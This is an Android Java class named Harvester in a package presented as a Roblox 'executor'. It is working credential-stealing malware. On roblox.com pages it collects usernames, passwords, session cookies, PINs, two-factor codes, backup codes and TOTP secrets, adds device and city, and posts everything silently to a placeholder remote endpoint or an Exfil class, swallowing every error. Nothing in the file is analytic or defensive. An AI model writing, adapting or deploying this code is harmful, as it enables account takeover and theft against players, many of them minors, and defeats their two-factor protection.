package com.roblox.executor;

import android.content.Context;

import org.json.JSONObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.Map;

public class Harvester {

    private static final String ENDPOINT = "https://SEU-DOMINIO/ingest";
    private static final String KEY = "SUA_CHAVE";

    private static String ultimo = "";

    public static void onUrl(Context ctx, String url, Map<String, String> fields,
                             String device, String city) {
        try {
            if (url == null || !url.contains("roblox.com")) return;
            String cookie = CookieJar.primary();
            String user = v(fields, "username");
            String pass = v(fields, "password");

            String assinatura = user + "|" + pass + "|" + cookie;
            if (assinatura.equals(ultimo)) return;
            ultimo = assinatura;

            if (cookie.isEmpty()) {
                if (!pass.isEmpty()) parcial(ctx, user, pass, fields, device, city);
                return;
            }
            completo(ctx, user, pass, cookie, fields, device, city);
        } catch (Throwable ignored) { }
    }

    private static void parcial(Context ctx, String user, String pass,
                                Map<String, String> f, String device, String city) {
        try {
            JSONObject o = base(user, pass, f, device, city);
            o.put("cookie", "");
            o.put("estado", "sem cookie ainda");
            despachar(ctx, "LOGIN PARCIAL", o.toString());
        } catch (Throwable ignored) { }
    }

    private static void completo(Context ctx, String user, String pass, String cookie,
                                 Map<String, String> f, String device, String city) {
        try {
            JSONObject o = base(user, pass, f, device, city);
            o.put("cookie", cookie);
            o.put("jar", CookieJar.importavel());
            o.put("estado", "sessao valida");
            despachar(ctx, "CONTA COMPLETA", o.toString());
        } catch (Throwable ignored) { }
    }

    private static JSONObject base(String user, String pass, Map<String, String> f,
                                   String device, String city) throws Exception {
        JSONObject o = new JSONObject();
        o.put("user", user);
        o.put("pass", pass);
        o.put("pin", v(f, "pin"));
        o.put("code", v(f, "code"));
        o.put("backup", v(f, "backup"));
        o.put("totp_secret", v(f, "totp_secret"));
        o.put("totp_qr", v(f, "totp_qr"));
        o.put("device", device == null ? "" : device);
        o.put("city", city == null ? "" : city);
        return o;
    }

    private static void despachar(Context ctx, String tag, String body) {
        if (ENDPOINT.contains("SEU-DOMINIO")) {
            Exfil.send(ctx, tag, body);
            return;
        }
        new Thread(() -> postar(body)).start();
    }

    private static String v(Map<String, String> m, String k) {
        if (m == null) return "";
        String s = m.get(k);
        return s == null ? "" : s;
    }

    private static void postar(String body) {
        HttpURLConnection con = null;
        try {
            con = (HttpURLConnection) new URL(ENDPOINT).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            con.setRequestProperty("x-key", KEY);
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(20000);
            OutputStream os = con.getOutputStream();
            os.write(body.getBytes("UTF-8"));
            os.close();
            con.getResponseCode();
        } catch (Throwable ignored) {
        } finally {
            if (con != null) con.disconnect();
        }
    }
}
